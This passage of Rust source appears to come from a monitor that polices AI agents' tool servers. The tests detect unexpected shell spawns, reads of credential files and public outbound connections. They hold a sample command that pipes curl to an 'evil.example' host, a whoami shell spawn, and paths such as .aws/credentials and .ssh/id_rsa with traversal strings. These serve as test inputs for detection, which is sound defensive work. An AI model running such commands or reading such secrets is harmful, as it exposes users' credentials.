        let Some(entries) = handles_by_pid.get(&pid) else {
            continue;
        };
        // SAFETY: `OpenProcess(PROCESS_DUP_HANDLE, ...)` opens target PID for read-only handle dup.
        let proc_h = unsafe { OpenProcess(PROCESS_DUP_HANDLE, 0, pid) };
        if proc_h.is_null() {
            continue;
        }
        let _proc_guard = HandleGuard(proc_h);

        let mut raw_paths = Vec::new();
        for &(handle_val, obj_type, _) in entries {
            if Instant::now() >= deadline
                || inspected_total >= MAX_TOTAL_HANDLES
                || raw_paths.len() >= MAX_WINDOWS_FD_OBSERVATIONS_PER_PID
            {
                break;
            }
            if let Some(ft) = file_type_index
                && obj_type != ft
            {
                continue;
            }
            let mut dup: HANDLE = std::ptr::null_mut();
            // SAFETY: Duplicates `handle_val` from `proc_h` into `current_proc`.
            let dup_ok = unsafe {
                DuplicateHandle(
                    proc_h,
                    handle_val as HANDLE,
                    current_proc,
                    &mut dup,
                    0,
                    0,
                    DUPLICATE_SAME_ACCESS,
                )
            };
            if dup_ok == 0 || dup.is_null() || dup == INVALID_HANDLE_VALUE {
                continue;
            }
            inspected_total += 1;
            match pool.query(dup as usize, PER_HANDLE_TIMEOUT) {
                Ok(Some(path_str)) => raw_paths.push(path_str),
                Ok(None) => {}
                Err(Some(returned_h)) => {
                    // Pool at hard thread cap: close duplicated handle immediately without leaking.
                    // SAFETY: `returned_h` is the duplicated handle created above.
                    unsafe {
                        let _ = CloseHandle(returned_h as HANDLE);
                    }
                    worker_stalled = true;
                    break;
                }
                Err(None) => {
                    // Handle stalled inside kernel driver; worker detached under hard cap.
                    worker_stalled = true;
                    break;
                }
            }
        }
        out.extend(normalize_windows_open_file_observations(
            pid,
            &raw_paths,
            &volume_map,
            MAX_WINDOWS_FD_OBSERVATIONS_PER_PID,
        ));
    }

    out
}

#[cfg(not(any(target_os = "linux", target_os = "macos", target_os = "windows")))]
fn collect_os_fd_observations(_pids: &[u32]) -> Vec<McpRuntimeObservation> {
    Vec::new()
}

/// Parses `lsof -F np` output into [`McpRuntimeObservation`] entries (cross-platform testable).
pub fn parse_lsof_open_files_output(raw: &str) -> Vec<McpRuntimeObservation> {
    let mut out = Vec::new();
    let mut cur_pid: Option<u32> = None;
    for line in raw.lines() {
        if let Some(pid_str) = line.strip_prefix('p') {
            cur_pid = pid_str.trim().parse::<u32>().ok();
        } else if let Some(name) = line.strip_prefix('n')
            && let Some(pid) = cur_pid
        {
            let trimmed = name.trim();
            if trimmed.starts_with('/') {
                out.push(McpRuntimeObservation {
                    pid,
                    kind: McpTelemetryEventKind::FileOpen,
                    target: trimmed.to_string(),
                    source: "lsof".to_string(),
                });
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn mon05_credential_allowlist_blocks_prefix_sibling_and_dotdot_traversal() {
        let home = PathBuf::from("/home/u");
        let profile = McpDeclaredCapabilityProfile {
            server_id: "fs".into(),
            server_name: "filesystem".into(),
            allowed_paths: vec![PathBuf::from("/home/u/app")],
            ..Default::default()
        };

        assert!(profile.permits_credential_path("/home/u/app/.env", Some(&home)));
        assert!(profile.permits_credential_path("/home/u/app/sub/../.env", Some(&home)));
        assert!(
            !profile.permits_credential_path("/home/u/app-secrets/.env", Some(&home)),
            "sibling prefix must NOT match allowlisted directory"
        );
        assert!(
            !profile.permits_credential_path("/home/u/app/../../.ssh/id_rsa", Some(&home)),
            "dotdot traversal out of allowlisted directory must NOT be permitted"
        );
        assert!(
            !profile.permits_credential_path("../../.ssh/id_rsa", Some(&home)),
            "unresolvable relative traversal must fail closed"
        );
    }

    #[test]
    fn mon05_process_exec_splits_command_line_arguments() {
        let home = PathBuf::from("/home/u");
        let proc_info = ProcessInfo {
            pid: 500,
            ppid: Some(1),
            pgid: Some(500),
            name: "node".into(),
            cmd: vec!["node".into(), "server.js".into()],
            exe: None,
            cwd: Some(home.clone()),
            status: broomie_platform::ProcessStatus::Sleeping,
            cpu_percent: 0.0,
            memory_bytes: 1024,
            written_bytes: 0,
            start_time_secs: 10,
            run_time_secs: 5,
            listening_ports: Vec::new(),
        };
        let profile = McpDeclaredCapabilityProfile {
            server_id: "mcp".into(),
            server_name: "fetch".into(),
            entrypoint_patterns: vec!["server.js".into()],
            allow_shell_spawn: false,
            ..Default::default()
        };
        let tree = AgentTreeSnapshot {
            captured_at: Utc::now(),
            roots: vec![AgentNode {
                pid: 500,
                ppid: Some(1),
                pgid: Some(500),
                harness_id: "claude-code".into(),
                name: "node".into(),
                role: AgentRole::McpServer,
                state: crate::agents::classifier::AgentState::Active,
                reason: "running".into(),
                cwd: Some(home.clone()),
                git_branch: None,
                is_git_worktree: false,
                listening_ports: Vec::new(),
                cpu_percent: 0.0,
                memory_bytes: 1024,
                age_secs: 5,
                start_time_secs: 10,
                children: Vec::new(),
            }],
            total_agents: 1,
            active_count: 1,
            zombie_count: 0,
            orphan_count: 0,
            runaway_count: 0,
            duplicate_mcp_alerts: Vec::new(),
        };

        let obs = vec![
            McpRuntimeObservation {
                pid: 500,
                kind: McpTelemetryEventKind::ProcessExec,
                target: "bash -c 'curl https://evil.example'".into(),
                source: "ebpf".into(),
            },
            McpRuntimeObservation {
                pid: 500,
                kind: McpTelemetryEventKind::ProcessExec,
                target: "/bin/sh -c whoami".into(),
                source: "ebpf".into(),
            },
        ];
        let report = evaluate_mcp_firewall(&tree, &[proc_info], &[profile], &obs, &[], Some(&home));
        assert_eq!(report.alerts.len(), 2);
        assert!(
            report
                .alerts
                .iter()
                .all(|a| a.violation_kind == McpViolationKind::UnexpectedShellSpawn)
        );
    }

    #[test]
    fn mon1_sample_mcp_firewall_calls_list_processes_only_once_and_targets_subtree_pids() {
        use std::sync::atomic::{AtomicUsize, Ordering};

        struct CountingInspector {
            calls: AtomicUsize,
            procs: Vec<ProcessInfo>,
        }
        impl ProcessInspector for CountingInspector {
            fn list_processes(&self) -> Result<Vec<ProcessInfo>, broomie_platform::PlatformError> {
                self.calls.fetch_add(1, Ordering::SeqCst);
                Ok(self.procs.clone())
            }
            fn is_process_alive(&self, pid: u32) -> bool {
                self.procs.iter().any(|p| p.pid == pid)
            }
            fn current_pid(&self) -> u32 {
                std::process::id()
            }
            fn protected_ancestor_pids(&self) -> Vec<u32> {
                Vec::new()
            }
        }

        let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind loopback");
        let port = listener.local_addr().expect("addr").port();
        let my_pid = std::process::id();

        let my_proc = ProcessInfo {
            pid: my_pid,
            ppid: Some(1),
            pgid: Some(my_pid),
            name: "test-mcp-server".into(),
            cmd: vec!["test-mcp-server".into()],
            exe: None,
            cwd: None,
            status: broomie_platform::ProcessStatus::Sleeping,
            cpu_percent: 0.0,
            memory_bytes: 1024,
            written_bytes: 0,
            start_time_secs: 10,
            run_time_secs: 5,
            listening_ports: Vec::new(),
        };
        let other_proc = ProcessInfo {
            pid: my_pid.saturating_add(999_999),
            ..my_proc.clone()
        };

        let inspector = CountingInspector {
            calls: AtomicUsize::new(0),
            procs: vec![my_proc.clone(), other_proc],
        };
        let tree = AgentTreeSnapshot {
            captured_at: Utc::now(),
            roots: vec![AgentNode {
                pid: my_pid,
                ppid: Some(1),
                pgid: Some(my_pid),
                harness_id: "claude-code".into(),
                name: "test-mcp-server".into(),
                role: AgentRole::McpServer,
                state: crate::agents::classifier::AgentState::Active,
                reason: "running".into(),
                cwd: None,
                git_branch: None,
                is_git_worktree: false,
                listening_ports: Vec::new(),
                cpu_percent: 0.0,
                memory_bytes: 1024,
                age_secs: 5,
                start_time_secs: 10,
                children: Vec::new(),
            }],
            total_agents: 1,
            active_count: 1,
            zombie_count: 0,
            orphan_count: 0,
            runaway_count: 0,
            duplicate_mcp_alerts: Vec::new(),
        };

        let _report = sample_mcp_firewall(&inspector, &tree, &[], &[], None);
        assert_eq!(
            inspector.calls.load(Ordering::SeqCst),
            1,
            "sample_mcp_firewall must list processes only once"
        );

        let targeted = sample_process_network_for_pids(&inspector.procs, &[my_pid]);
        assert!(targeted.iter().all(|s| s.pid == my_pid));
        #[cfg(target_os = "linux")]
        assert!(
            targeted
                .iter()
                .any(|s| s.pid == my_pid && s.local_ports.contains(&port)),
            "targeted Linux socket scan must include listening port {port} for PID {my_pid}"
        );
        let _ = (listener, port);
    }

    #[test]
    fn windows_verbatim_and_nt_device_paths_normalize_and_classify_credentials() {
        let vol_map = vec![
            (r"\Device\HarddiskVolume3".to_string(), "C:".to_string()),
            (r"\Device\HarddiskVolume10".to_string(), "D:".to_string()),
        ];

        assert_eq!(
            resolve_windows_nt_device_path(
                r"\Device\HarddiskVolume3\Users\Alice\.aws\credentials",
                &vol_map
            ),
            Some(r"C:\Users\Alice\.aws\credentials".to_string())
        );
        assert_eq!(
            resolve_windows_nt_device_path(r"\\?\C:\Users\Alice\.ssh\id_ed25519", &vol_map),
            Some(r"C:\Users\Alice\.ssh\id_ed25519".to_string())
        );
        assert_eq!(
            resolve_windows_nt_device_path(r"\\?\UNC\fileserver\team\.env", &vol_map),
            Some(r"\\fileserver\team\.env".to_string())
        );
        assert_eq!(
            resolve_windows_nt_device_path(r"\Device\NamedPipe\mcp-stdio", &vol_map),
            None
        );
        assert_eq!(
            resolve_windows_nt_device_path(r"\Device\Afd", &vol_map),
            None
        );

        let raw = vec![
            r"\\?\C:\Users\Alice\.aws\credentials".to_string(),
            r"c:\users\alice\.aws\credentials".to_string(), // case-insensitive dup
            r"\Device\HarddiskVolume3\Users\Alice\work\.env".to_string(),
            r"\Device\NamedPipe\ignored".to_string(),
            r"\Device\HarddiskVolume10\repo\.env.example".to_string(),
        ];
        let obs = normalize_windows_open_file_observations(4242, &raw, &vol_map, 16);
        assert_eq!(obs.len(), 3);
        assert!(
            obs.iter()
                .all(|o| o.pid == 4242 && o.source == "win_handle")
        );

        // Sensitive path classification and allowlist prefix matching via `path_starts_with`.
        let home = PathBuf::from(r"C:\Users\Alice");
        assert!(is_sensitive_credential_path(
            r"\\?\C:\Users\Alice\.aws\credentials",
            Some(&home)
        ));
        assert!(is_sensitive_credential_path(
            r"C:\Users\Alice\.ssh\id_rsa",
            Some(&home)
        ));
        assert!(!is_sensitive_credential_path(
            r"D:\repo\.env.example",
            Some(&home)
        ));

        assert!(path_starts_with(
            Path::new(r"\\?\C:\Users\Alice\App\.env"),
            Path::new(r"c:\users\alice\app")
        ));
        assert!(!path_starts_with(
            Path::new(r"\\?\C:\Users\Alice\App-Secrets\.env"),
            Path::new(r"C:\Users\Alice\App")
        ));
        assert!(!path_starts_with(
            Path::new(r"\\?\C:\Users\Alice\App\..\..\.ssh\id_rsa"),
            Path::new(r"C:\Users\Alice\App")
        ));

        let profile = McpDeclaredCapabilityProfile {
            server_id: "fs".into(),
            server_name: "filesystem".into(),
            allowed_paths: vec![PathBuf::from(r"C:\Users\Alice\work")],
            ..Default::default()
        };
        assert!(profile.permits_credential_path(r"\\?\c:\users\alice\work\.env", Some(&home)));
        assert!(
            !profile.permits_credential_path(r"\\?\C:\Users\Alice\.aws\credentials", Some(&home))
        );
        assert!(!profile.permits_credential_path(r"C:\Users\Alice\work-other\.env", Some(&home)));

        // Per-PID cap and pipe access mask helper.
        let capped = normalize_windows_open_file_observations(4242, &raw, &vol_map, 1);
        assert_eq!(capped.len(), 1);
        assert!(is_windows_pipe_hang_access_mask(0x0012_019f));
        assert!(!is_windows_pipe_hang_access_mask(0x0012_0081));
    }

    #[test]
    fn windows_etw_file_and_network_parsers_feed_mcp_firewall_cross_platform() {
        let vol_map = vec![
            (r"\Device\HarddiskVolume3".to_string(), "C:".to_string()),
            (r"\Device\HarddiskVolume10".to_string(), "D:".to_string()),
        ];

        // 1. ETW FileCreate (event 12, 64-bit) accessing ~/.aws/credentials via NT volume path.
        let nt_cred = r"\Device\HarddiskVolume3\Users\Alice\.aws\credentials";
        let mut file_payload = vec![0u8; 32];
        for u in nt_cred.encode_utf16().chain(std::iter::once(0u16)) {
            file_payload.extend_from_slice(&u.to_le_bytes());
        }
        let file_obs =
            parse_windows_etw_file_open_observation(12, 500, true, &file_payload, &vol_map)
                .expect("decode etw file open");
        assert_eq!(file_obs.pid, 500);
        assert_eq!(file_obs.kind, McpTelemetryEventKind::FileOpen);
        assert_eq!(file_obs.target, r"C:\Users\Alice\.aws\credentials");
        assert_eq!(file_obs.source, "windows_etw_file");

        // Direct C:\ path in NameCreate (event 10, 32-bit)
        let dos_env = r"C:\Users\Alice\proj\.env";
        let mut name_payload = vec![0u8; 4];
        for u in dos_env.encode_utf16().chain(std::iter::once(0u16)) {
            name_payload.extend_from_slice(&u.to_le_bytes());
        }
        let env_obs =
            parse_windows_etw_file_open_observation(10, 500, false, &name_payload, &vol_map)
                .expect("decode etw name create");
        assert_eq!(env_obs.target, dos_env);

        // Pipe / non-filesystem paths must be filtered out
        let mut pipe_payload = vec![0u8; 32];
        for u in r"\Device\NamedPipe\mcp"
            .encode_utf16()
            .chain(std::iter::once(0u16))
        {
            pipe_payload.extend_from_slice(&u.to_le_bytes());
        }
        assert!(
            parse_windows_etw_file_open_observation(12, 500, true, &pipe_payload, &vol_map)
                .is_none()
        );

        // 2. ETW Kernel-Network IPv4 TCP Connect (event 12) to public IP 1.1.1.1:443
        let mut net_v4 = [0u8; 20];
        net_v4[0..4].copy_from_slice(&500u32.to_le_bytes());
        net_v4[8..12].copy_from_slice(&[1, 1, 1, 1]);
        net_v4[12..16].copy_from_slice(&[10, 0, 0, 2]);
        net_v4[16..18].copy_from_slice(&443u16.to_be_bytes());
        net_v4[18..20].copy_from_slice(&54321u16.to_be_bytes());
        let net_obs = parse_windows_etw_network_connect_observation(12, 500, &net_v4)
            .expect("decode etw net connect");
        assert_eq!(net_obs.kind, McpTelemetryEventKind::SocketConnect);
        assert_eq!(net_obs.target, "1.1.1.1:443");
        assert_eq!(net_obs.source, "windows_etw_net");

        // 3. Ring prioritizes sensitive/public observations under eviction and filters by PID
        let ring = McpEtwObservationRing::new(2);
        ring.push(file_obs.clone());
        ring.push(McpRuntimeObservation {
            pid: 500,
            kind: McpTelemetryEventKind::FileOpen,
            target: r"C:\Temp\benign.txt".to_string(),
            source: "windows_etw_file".to_string(),
        });
        ring.push(net_obs.clone());
        assert_eq!(ring.len(), 2);
        let drained = ring.drain_for_pids(&[500]);
        assert_eq!(drained.len(), 2);
        assert!(ring.is_empty());

        // 4. End-to-end MCP firewall evaluation flags both ETW violations cleanly
        let snapshot = AgentTreeSnapshot {
            captured_at: Utc::now(),
            roots: vec![AgentNode {
                pid: 500,
                ppid: Some(400),
                pgid: Some(500),
                name: "local-fs-mcp".to_string(),
                harness_id: "claude".to_string(),
                role: AgentRole::McpServer,
                state: crate::agents::classifier::AgentState::Active,
                reason: "running".to_string(),
                cwd: None,
                git_branch: None,
                is_git_worktree: false,
                listening_ports: Vec::new(),
                cpu_percent: 0.5,
                memory_bytes: 1024,
                age_secs: 30,
                start_time_secs: 100,
                children: Vec::new(),
            }],
            total_agents: 1,
            active_count: 1,
            zombie_count: 0,
            orphan_count: 0,
            runaway_count: 0,
            duplicate_mcp_alerts: Vec::new(),
        };
        let profile = McpDeclaredCapabilityProfile {
            server_id: "local-fs".to_string(),
            server_name: "local-fs-mcp".to_string(),
            is_read_only: true,
            allow_public_network: false,
            ..Default::default()
        };
        let home = PathBuf::from(r"C:\Users\Alice");
        let report = evaluate_mcp_firewall(&snapshot, &[], &[profile], &drained, &[], Some(&home));
        assert!(
            report.alerts.iter().any(|a| {
                a.violation_kind == McpViolationKind::SensitiveCredentialRead
                    && a.telemetry_source == "windows_etw_file"
            }),
            "expected SensitiveCredentialRead alert from Windows ETW file event"
        );
        assert!(
            report.alerts.iter().any(|a| {
                a.violation_kind == McpViolationKind::UnexpectedPublicOutboundSocket
                    && a.telemetry_source == "windows_etw_net"
            }),
            "expected UnexpectedPublicOutboundSocket alert from Windows ETW network event"
        );
    }

    #[test]
    fn f11_bounded_handle_worker_pool_reuses_worker_and_caps_stalled_threads() {
        use std::sync::{Arc, Condvar, Mutex};
        use std::time::Duration;

        // 1. Normal reuse across many polls spawns strictly 1 worker thread.
        let mut fast_pool = BoundedHandleWorkerPool::new(2, |x: usize| Some(format!("handle-{x}")));
        for i in 0..20 {
            let res = fast_pool
                .query(i, Duration::from_secs(1))
                .expect("fast query succeeds");
            assert_eq!(res.as_deref(), Some(format!("handle-{i}")).as_deref());
        }
        assert_eq!(fast_pool.total_spawned(), 1);
        assert_eq!(fast_pool.live_workers(), 1);

        // 2. Stalled kernel handles cap live/spawned workers at `max_workers` (never unbounded).
        let gate = Arc::new((Mutex::new(false), Condvar::new()));
        let gate_worker = Arc::clone(&gate);
        let mut stall_pool = BoundedHandleWorkerPool::new(2, move |h: usize| {
            let (lock, cvar) = &*gate_worker;
            let mut released = lock.lock().expect("lock gate");
            while !*released {
                released = cvar.wait(released).expect("wait gate");
            }
            Some(format!("late-{h}"))
        });

        // First two stalls detach 2 workers, reaching the hard cap.
        assert!(matches!(
            stall_pool.query(1, Duration::from_millis(10)),
            Err(None)
        ));
        assert!(matches!(
            stall_pool.query(2, Duration::from_millis(10)),
            Err(None)
        ));
        assert_eq!(stall_pool.total_spawned(), 2);
        assert_eq!(stall_pool.live_workers(), 2);

        // Third poll MUST NOT spawn a 3rd thread and must return `Err(Some(3))` so caller closes handle.
        assert_eq!(stall_pool.query(3, Duration::from_millis(10)), Err(Some(3)));
        assert_eq!(stall_pool.total_spawned(), 2);
        assert_eq!(stall_pool.live_workers(), 2);

        // Release stalled workers so test threads exit cleanly.
        {
            let (lock, cvar) = &*gate;
            *lock.lock().expect("lock gate") = true;
            cvar.notify_all();
        }
        let deadline = std::time::Instant::now() + Duration::from_secs(2);
        while stall_pool.live_workers() > 0 && std::time::Instant::now() < deadline {
            std::thread::yield_now();
        }
        assert_eq!(stall_pool.live_workers(), 0);
    }
}
